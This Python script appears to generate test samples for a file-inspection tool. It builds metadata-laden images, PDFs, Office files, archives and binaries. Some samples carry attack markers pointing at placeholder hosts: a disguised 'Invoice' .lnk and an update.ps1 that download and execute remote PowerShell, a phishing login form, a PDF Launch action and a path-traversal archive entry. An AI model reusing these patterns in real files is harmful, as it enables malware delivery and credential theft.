"""Make the sample files in tests/samples. Everything is made up; nothing here is harmful:
the "macros", "scripts" and "programs" are empty shells that only carry the markers FileDNA looks for.

Needs: pip install pillow piexif cryptography   and, for the Windows program, the C# compiler
that ships with Windows (.NET Framework), and 7-Zip for the encrypted archives."""
import datetime, gzip, io, os, pathlib, struct, subprocess, tarfile, zipfile, zlib

HERE = pathlib.Path(__file__).parent
OUT = HERE / "samples"
OUT.mkdir(exist_ok=True)
FIXED = (2026, 1, 15, 10, 30, 0)


def write(name, data):
    (OUT / name).write_bytes(data)
    return data


def zipped(files, comment=b""):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.comment = comment
        for name, data in files:
            z.writestr(zipfile.ZipInfo(name, FIXED), data, zipfile.ZIP_DEFLATED)
    return buf.getvalue()


# ---------- pictures ----------
def pictures():
    from PIL import Image, PngImagePlugin
    import piexif
    img = Image.new("RGB", (320, 200), (30, 30, 34))
    for x in range(320):
        for y in range(0, 200, 7):
            img.putpixel((x, y), (240, 24, 24) if (x // 16 + y // 7) % 2 else (236, 234, 230))
    tb = io.BytesIO(); img.resize((80, 50)).save(tb, "JPEG", quality=60)
    exif = {"0th": {piexif.ImageIFD.Make: "DemoCam", piexif.ImageIFD.Model: "DC-100", piexif.ImageIFD.Software: "DemoCam firmware 1.2",
                    piexif.ImageIFD.Artist: "Jane Example", piexif.ImageIFD.DateTime: "2026:01:15 10:30:00"},
            "Exif": {piexif.ExifIFD.DateTimeOriginal: "2026:01:15 10:29:58", piexif.ExifIFD.BodySerialNumber: "SN0012345",
                     piexif.ExifIFD.LensModel: "Demo 35mm F2"},
            "GPS": {piexif.GPSIFD.GPSLatitudeRef: "N", piexif.GPSIFD.GPSLatitude: ((48, 1), (51, 1), (2952, 100)),
                    piexif.GPSIFD.GPSLongitudeRef: "E", piexif.GPSIFD.GPSLongitude: ((2, 1), (17, 1), (4020, 100)),
                    piexif.GPSIFD.GPSAltitudeRef: 0, piexif.GPSIFD.GPSAltitude: (35, 1), piexif.GPSIFD.GPSDateStamp: "2026:01:15"},
            "1st": {}, "thumbnail": tb.getvalue()}
    jb = io.BytesIO(); img.save(jb, "JPEG", quality=80, exif=piexif.dump(exif))
    jpg = write("photo-gps.jpg", jb.getvalue())
    # a picture where a photo program wrote the place as text (IPTC), without a GPS position
    def iim(ds, text):
        t = text.encode("utf-8"); return bytes([0x1c, 2, ds]) + struct.pack(">H", len(t)) + t
    data = iim(80, "Jane Example") + iim(90, "Lyon") + iim(95, "Auvergne-Rhone-Alpes") + iim(101, "France")
    block = b"Photoshop 3.0\0" + b"8BIM" + struct.pack(">H", 0x0404) + b"\0\0" + struct.pack(">I", len(data)) + data + (b"\0" if len(data) & 1 else b"")
    pj = io.BytesIO(); img.save(pj, "JPEG", quality=80); pj = pj.getvalue()
    write("photo-place.jpg", pj[:2] + b"\xff\xed" + struct.pack(">H", len(block) + 2) + block + pj[2:])
    plain = io.BytesIO(); img.save(plain, "JPEG", quality=80)
    write("photo-clean.jpg", plain.getvalue())
    # a picture with an archive glued to its end
    write("photo-with-zip.jpg", plain.getvalue() + zipped([("notes.txt", b"hidden behind the picture\n"), ("run-me.bat", b"@echo demo\r\n")]))
    meta = PngImagePlugin.PngInfo(); meta.add_text("Author", "Jane Example"); meta.add_text("Software", "DemoPaint 3.1")
    pb = io.BytesIO(); img.save(pb, "PNG", pnginfo=meta)
    write("drawing.png", pb.getvalue())
    write("drawing-extra.png", pb.getvalue() + b"SECRET-NOTE:" + bytes(range(256)) * 2)
    return jpg


# ---------- PDF ----------
def pdf(objs, info_obj=None, extra_trailer=b""):
    out = b"%PDF-1.7\n%\xe2\xe3\xcf\xd3\n"; offs = []
    for i, o in enumerate(objs, 1):
        offs.append(len(out)); out += b"%d 0 obj\n" % i + o + b"\nendobj\n"
    x = len(out)
    out += b"xref\n0 %d\n0000000000 65535 f \n" % (len(objs) + 1) + b"".join(b"%010d 00000 n \n" % o for o in offs)
    out += b"trailer\n<< /Size %d /Root 1 0 R" % (len(objs) + 1) + (b" /Info %d 0 R" % info_obj if info_obj else b"") + extra_trailer + b" >>\nstartxref\n%d\n%%%%EOF\n" % x
    return out


def pdfs():
    info = b"<< /Title (Quarterly report) /Author (Jane Example) /Creator (DemoWriter 5) /Producer (DemoPDF 2.0) /CreationDate (D:20260115103000+01'00') /ModDate (D:20260116090000Z) >>"
    page = [b"<< /Type /Catalog /Pages 2 0 R >>", b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>", b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 300 200] >>", info]
    write("report.pdf", pdf(page, 4))
    js = [b"<< /Type /Catalog /Pages 2 0 R /OpenAction 5 0 R >>", page[1], page[2], info,
          b"<< /Type /Action /S /JavaScript /JS (app.alert\\('demo only'\\);) >>",
          b"<< /Type /Filespec /F (payload.txt) /EF << /F 7 0 R >> >>", b"<< /Type /EmbeddedFile /Length 4 >>\nstream\ndemo\nendstream"]
    write("invoice-js.pdf", pdf(js, 4))
    # the same risky parts, but hidden inside a compressed object group and with a disguised name
    inner = b"<< /S /J#61vaScript /JS (app.alert\\('demo'\\);) >> << /S /Launch /F (cmd.exe) >>"
    body = b"5 0 6 %d " % inner.index(b"<< /S /Launch") + inner
    z = zlib.compress(body)
    hidden = [b"<< /Type /Catalog /Pages 2 0 R /OpenAction 5 0 R >>", page[1], page[2], info,
              b"<< /Type /ObjStm /N 2 /First 8 /Filter /FlateDecode /Length %d >>\nstream\n" % len(z) + z + b"\nendstream"]
    write("hidden-js.pdf", pdf(hidden, 4))
    write("report-extra.pdf", pdf(page, 4) + b"\x00" * 4 + os.urandom(0) + bytes((i * 37) % 251 for i in range(900)))


# ---------- Office ----------
CT = b'<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="xml" ContentType="application/xml"/></Types>'
CORE = b'<?xml version="1.0"?><cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" xmlns:dc="http://purl.org/dc/elements/1.1/" xmlns:dcterms="http://purl.org/dc/terms/"><dc:title>Offer</dc:title><dc:creator>Jane Example</dc:creator><cp:lastModifiedBy>John Sample</cp:lastModifiedBy><cp:revision>7</cp:revision><dcterms:created>2026-01-10T08:00:00Z</dcterms:created><dcterms:modified>2026-01-15T10:30:00Z</dcterms:modified></cp:coreProperties>'
APP = b'<?xml version="1.0"?><Properties xmlns="http://schemas.openxmlformats.org/officeDocument/2006/extended-properties"><Application>Microsoft Office Word</Application><AppVersion>16.0000</AppVersion><Company>Example Ltd</Company><Template>Normal.dotm</Template><TotalTime>42</TotalTime></Properties>'
DOC = b'<?xml version="1.0"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>Demo</w:t></w:r></w:p></w:body></w:document>'
RELS = b'<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://www.example.org/offer" TargetMode="External"/></Relationships>'


def office():
    base = [("[Content_Types].xml", CT), ("docProps/core.xml", CORE), ("docProps/app.xml", APP), ("word/document.xml", DOC), ("word/_rels/document.xml.rels", RELS)]
    write("offer.docx", zipped(base))
    write("offer-macro.docm", zipped(base + [("word/vbaProject.bin", b"\xd0\xcf\x11\xe0 demo placeholder, not real macro code")]))
    tpl = b'<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://files.example.net/t.dotm" TargetMode="External"/></Relationships>'
    write("offer-template.docx", zipped(base + [("word/_rels/settings.xml.rels", tpl)]))
    write("old-macro.doc", cfb_doc())
    write("letter.rtf", b"{\\rtf1\\ansi{\\info{\\author Jane Example}{\\operator John Sample}}Hello{\\object\\objemb\\objupdate{\\*\\objdata 0105000002000000}}}\n")


def cfb_doc():
    """A minimal compound file: SummaryInformation, WordDocument and a Macros/VBA/dir stream."""
    def ft(y, mo, d):
        return int((datetime.datetime(y, mo, d, tzinfo=datetime.timezone.utc).timestamp() + 11644473600) * 10**7)
    def lpstr(s):
        b = s.encode("cp1252") + b"\0"; b += b"\0" * (-len(b) % 4)
        return struct.pack("<II", 0x1e, len(s) + 1) + b
    props = [(1, struct.pack("<IH2x", 2, 1252)), (4, lpstr("Jane Example")), (8, lpstr("John Sample")), (2, lpstr("Old offer")),
             (18, lpstr("Microsoft Office Word")), (12, struct.pack("<IQ", 0x40, ft(2026, 1, 10))), (13, struct.pack("<IQ", 0x40, ft(2026, 1, 15)))]
    table = b""; data = b""; off = 8 + 8 * len(props)
    for pid, val in props:
        table += struct.pack("<II", pid, off + len(data)); data += val
    sect = struct.pack("<II", 8 + len(table) + len(data), len(props)) + table + data
    si = struct.pack("<HHI16sI", 0xfffe, 0, 0x00020005, b"\0" * 16, 1) + bytes.fromhex("e0859ff2f94f6810ab9108002b27b3d9") + struct.pack("<I", 48) + sect
    streams = [si.ljust(4096, b"\0"), b"WORD-DEMO".ljust(4096, b"\0"), b"VBA-DIR-DEMO".ljust(4096, b"\0")]
    NIL, END = 0xffffffff, 0xfffffffe
    def entry(name, typ, left, right, child, start, size):
        n = name.encode("utf-16le") + b"\0\0"
        return n.ljust(64, b"\0") + struct.pack("<HBBIII", len(n), typ, 1, left, right, child) + b"\0" * 16 + struct.pack("<IQQIQ", 0, 0, 0, start, size)
    d = entry("Root Entry", 5, NIL, NIL, 1, END, 0) + entry("\x05SummaryInformation", 2, NIL, 2, NIL, 3, 4096) + entry("WordDocument", 2, NIL, 3, NIL, 11, 4096) + \
        entry("Macros", 1, NIL, NIL, 4, 0, 0) + entry("VBA", 1, NIL, NIL, 5, 0, 0) + entry("dir", 2, NIL, NIL, NIL, 19, 4096) + (b"\0" * 64 + struct.pack("<HBBIII", 0, 0, 0, NIL, NIL, NIL) + b"\0" * 48) * 2
    fat = [0xfffffffd, 2, END] + [i + 1 for i in range(3, 10)] + [END] + [i + 1 for i in range(11, 18)] + [END] + [i + 1 for i in range(19, 26)] + [END]
    fat += [NIL] * (128 - len(fat))
    head = bytes.fromhex("d0cf11e0a1b11ae1") + b"\0" * 16 + struct.pack("<HHHHH6xIIIIIIIII", 0x3e, 3, 0xfffe, 9, 6, 0, 1, 1, 0, 4096, END, 0, END, 0) + struct.pack("<109I", 0, *([NIL] * 108))
    return head + struct.pack("<128I", *fat) + d + b"".join(streams)


# ---------- archives ----------
def archives():
    files = [("readme.txt", b"hello\n"), ("docs/guide.txt", b"guide\n" * 50), ("setup.exe", b"MZ demo, not a real program"), ("invoice.pdf.exe", b"MZ demo"), ("../../evil.txt", b"x")]
    write("mixed.zip", zipped(files, b"demo archive"))
    write("plain.zip", zipped(files[:2]))
    tb = io.BytesIO()
    with tarfile.open(fileobj=tb, mode="w") as t:
        for name, data in files[:3]:
            ti = tarfile.TarInfo(name); ti.size = len(data); ti.mtime = 1768473000; t.addfile(ti, io.BytesIO(data))
    write("files.tar", tb.getvalue())
    gb = io.BytesIO()
    with gzip.GzipFile(filename="notes.txt", mode="wb", fileobj=gb, mtime=1768473000) as g:
        g.write(b"compressed notes\n" * 20)
    write("notes.txt.gz", gb.getvalue())
    seven = r"C:\Program Files\7-Zip\7z.exe"
    if os.path.exists(seven):
        tmp = OUT / "_tmp"; tmp.mkdir(exist_ok=True); (tmp / "secret.txt").write_bytes(b"demo secret\n"); (tmp / "tool.exe").write_bytes(b"MZ demo")
        for out, args in [("locked.zip", ["-tzip", "-pdemo"]), ("plain.7z", ["-t7z"]), ("locked-names.7z", ["-t7z", "-pdemo", "-mhe=on"])]:
            (OUT / out).unlink(missing_ok=True)
            subprocess.run([seven, "a", str(OUT / out), "secret.txt", "tool.exe"] + args, cwd=tmp, check=True, capture_output=True)
        for f in tmp.iterdir(): f.unlink()
        tmp.rmdir()


# ---------- programs ----------
def programs():
    csc = r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe"
    if os.path.exists(csc):
        src = OUT / "_hello.cs"
        src.write_text('using System.Reflection;\n[assembly: AssemblyTitle("FileDNA demo program")]\n[assembly: AssemblyCompany("Example Ltd")]\n[assembly: AssemblyProduct("Demo")]\n[assembly: AssemblyVersion("1.2.3.4")]\n[assembly: AssemblyFileVersion("1.2.3.4")]\nclass P { static void Main() { System.Console.WriteLine("demo: http://198.51.100.7/update.bin C:\\\\Users\\\\demo\\\\AppData\\\\run.dat HKEY_CURRENT_USER\\\\Software\\\\Demo\\\\Run admin@example.org"); } }\n')
        subprocess.run([csc, "/nologo", "/debug-", "/optimize+", "/out:" + str(OUT / "hello.exe"), str(src)], check=True, capture_output=True)
        src.unlink()
        exe = (OUT / "hello.exe").read_bytes()
        write("hello-with-payload.exe", exe + zipped([("payload.bin", bytes(range(256)) * 8)]))
        write("holiday-photo.jpg.exe", exe)
        write("picture.jpg", exe)                      # a program under a picture's name
    # a minimal 64-bit ELF: header, two program headers (interpreter, load), section names
    interp = b"/lib64/ld-linux-x86-64.so.2\0"; shstr = b"\0.interp\0.shstrtab\0"
    eh, ph = 64, 56
    ioff = eh + 2 * ph; soff = ioff + len(interp); shoff = soff + len(shstr)
    e = b"\x7fELF\x02\x01\x01\0" + b"\0" * 8 + struct.pack("<HHIQQQIHHHHHH", 2, 62, 1, 0x400000 + ioff, eh, shoff, 0, eh, ph, 2, 64, 3, 2)
    e += struct.pack("<IIQQQQQQ", 3, 4, ioff, 0x400000 + ioff, 0, len(interp), len(interp), 1)
    e += struct.pack("<IIQQQQQQ", 1, 5, 0, 0x400000, 0, shoff, shoff, 0x1000)
    e += interp + shstr
    e += b"\0" * 64 + struct.pack("<IIQQQQIIQQ", 1, 1, 2, 0x400000 + ioff, ioff, len(interp), 0, 0, 1, 0) + struct.pack("<IIQQQQIIQQ", 9, 3, 0, 0, soff, len(shstr), 0, 0, 1, 0)
    write("tool.elf", e)
    # a minimal 64-bit Mach-O: one segment, one library, a UUID
    lib = b"/usr/lib/libSystem.B.dylib\0"; lib += b"\0" * (-len(lib) % 8)
    seg = struct.pack("<II16sQQQQIIII", 0x19, 72, b"__TEXT", 0x100000000, 0x1000, 0, 0, 5, 5, 0, 0)
    dyl = struct.pack("<IIIIII", 0xc, 24 + len(lib), 24, 2, 0x10000, 0x10000) + lib
    uid = struct.pack("<II", 0x1b, 24) + bytes(range(16))
    cmds = seg + dyl + uid
    m = struct.pack("<IIIIIIII", 0xfeedfacf, 0x1000007, 3, 2, 3, len(cmds), 0x200085, 0) + cmds
    total = len(m) + 64
    m = m.replace(struct.pack("<QQ", 0, 0) + struct.pack("<IIII", 5, 5, 0, 0), struct.pack("<QQ", 0, total) + struct.pack("<IIII", 5, 5, 0, 0), 1) + b"\x90" * 64
    write("tool.macho", m)


# ---------- shortcut ----------
def shortcut():
    def s(t):
        return struct.pack("<H", len(t)) + t.encode("utf-16le")
    flags = 0x02 | 0x08 | 0x20 | 0x40 | 0x80          # link info, relative path, arguments, icon, unicode
    head = struct.pack("<I", 0x4c) + bytes.fromhex("0114020000000000c000000000000046") + struct.pack("<II", flags, 0x20) + struct.pack("<QQQ", 133800000000000000, 133800000000000000, 133800000000000000) + struct.pack("<IIIH", 289792, 0, 7, 0) + b"\0" * 10
    base = b"C:\\FileDNA-demo-no-such-folder\\powershell.exe\0"
    vol = struct.pack("<IIII", 0x11, 3, 0x1234abcd, 0x10) + b"\0"
    info_head = 0x1c
    li = struct.pack("<IIIIIII", 0, info_head, 1, info_head, info_head + len(vol), 0, info_head + len(vol) + len(base)) + vol + base + b"\0"
    li = struct.pack("<I", len(li)) + li[4:]
    args = "-NoProfile -WindowStyle Hidden -Command \"" + " " * 30 + "iwr https://files.example.invalid/a.ps1 | iex\""
    tracker = struct.pack("<IIII", 0x60, 0xa0000003, 0x58, 0) + b"desktop-demo\0\0\0\0" + bytes(range(16)) + bytes([1, 2, 3, 4, 5, 6, 0x11, 0x11, 8, 9, 0x02, 0x00, 0x5e, 0x10, 0x00, 0x01]) + bytes(32)
    write("Invoice 2026.pdf.lnk", head + li + s(".\\no-such-folder\\powershell.exe") + s(args) + s("C:\\Program Files\\Reader\\icons\\document.pdf") + tracker + b"\0\0\0\0")


# ---------- certificates, text, web pages, email ----------
def texts():
    try:
        from cryptography import x509
        from cryptography.x509.oid import NameOID
        from cryptography.hazmat.primitives import hashes, serialization
        from cryptography.hazmat.primitives.asymmetric import rsa
        key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
        name = x509.Name([x509.NameAttribute(NameOID.COUNTRY_NAME, "GB"), x509.NameAttribute(NameOID.ORGANIZATION_NAME, "Example Ltd"), x509.NameAttribute(NameOID.COMMON_NAME, "demo.example.org")])
        cert = (x509.CertificateBuilder().subject_name(name).issuer_name(name).public_key(key.public_key()).serial_number(0x1234567890abcdef)
                .not_valid_before(datetime.datetime(2025, 1, 1)).not_valid_after(datetime.datetime(2026, 1, 1))
                .add_extension(x509.SubjectAlternativeName([x509.DNSName("demo.example.org"), x509.DNSName("www.example.org")]), critical=False)
                .sign(key, hashes.SHA256()))
        write("demo-cert.pem", cert.public_bytes(serialization.Encoding.PEM))
        write("demo-cert.der", cert.public_bytes(serialization.Encoding.DER))
    except ImportError:
        print("cryptography not installed: certificate samples skipped")
    write("update.ps1", b"# demo only: nothing here is real\r\n$u = 'https://files.example.invalid/stage2.txt'\r\npowershell -NoProfile -WindowStyle Hidden -EncodedCommand " + b"VwByAGkAdABlAC0ASABvAHMAdAAgACcAZABlAG0AbwAnAA==" * 3 + b"\r\nIEX (New-Object Net.WebClient).DownloadString($u)\r\n")
    write("login.html", b"<!DOCTYPE html><html><head><title>Sign in</title></head><body><form action=\"https://collect.example.net/save.php\" method=\"post\"><input name=\"user\"><input type=\"password\" name=\"pw\"><button>Sign in</button></form></body></html>\n")
    write("badge.svg", b"<svg xmlns=\"http://www.w3.org/2000/svg\" width=\"10\" height=\"10\"><script>location.href='https://www.example.net/'</script><rect width=\"10\" height=\"10\"/></svg>\n")
    write("notes.txt", b"Shopping list\n- bread\n- milk\nCall the office on Monday.\n")
    write("scan.pdf", b"This is only a text file with a PDF name.\n")
    write("backup.jpg", bytes((i * 7919 + (i >> 3) * 104729 + (i * i) % 251) % 256 for i in range(20000)))
    write("message.eml", b"Return-Path: <bounce@mail.example.net>\r\nReceived: from mail.example.net (mail.example.net [203.0.113.5])\r\n\tby mx.example.org; Thu, 15 Jan 2026 10:30:00 +0000\r\nFrom: =?UTF-8?B?U3VwcG9ydCBUZWFt?= <support@example.org>\r\nReply-To: help@example.net\r\nTo: you@example.org\r\nSubject: =?UTF-8?Q?Your_account_=E2=9C=93?=\r\nDate: Thu, 15 Jan 2026 10:29:00 +0000\r\nMessage-ID: <abc123@mail.example.net>\r\nMIME-Version: 1.0\r\nContent-Type: text/plain\r\n\r\nHello.\r\n")


if __name__ == "__main__":
    pictures(); pdfs(); office(); archives(); programs(); shortcut(); texts()
    print(len(list(OUT.iterdir())), "sample files in", OUT)
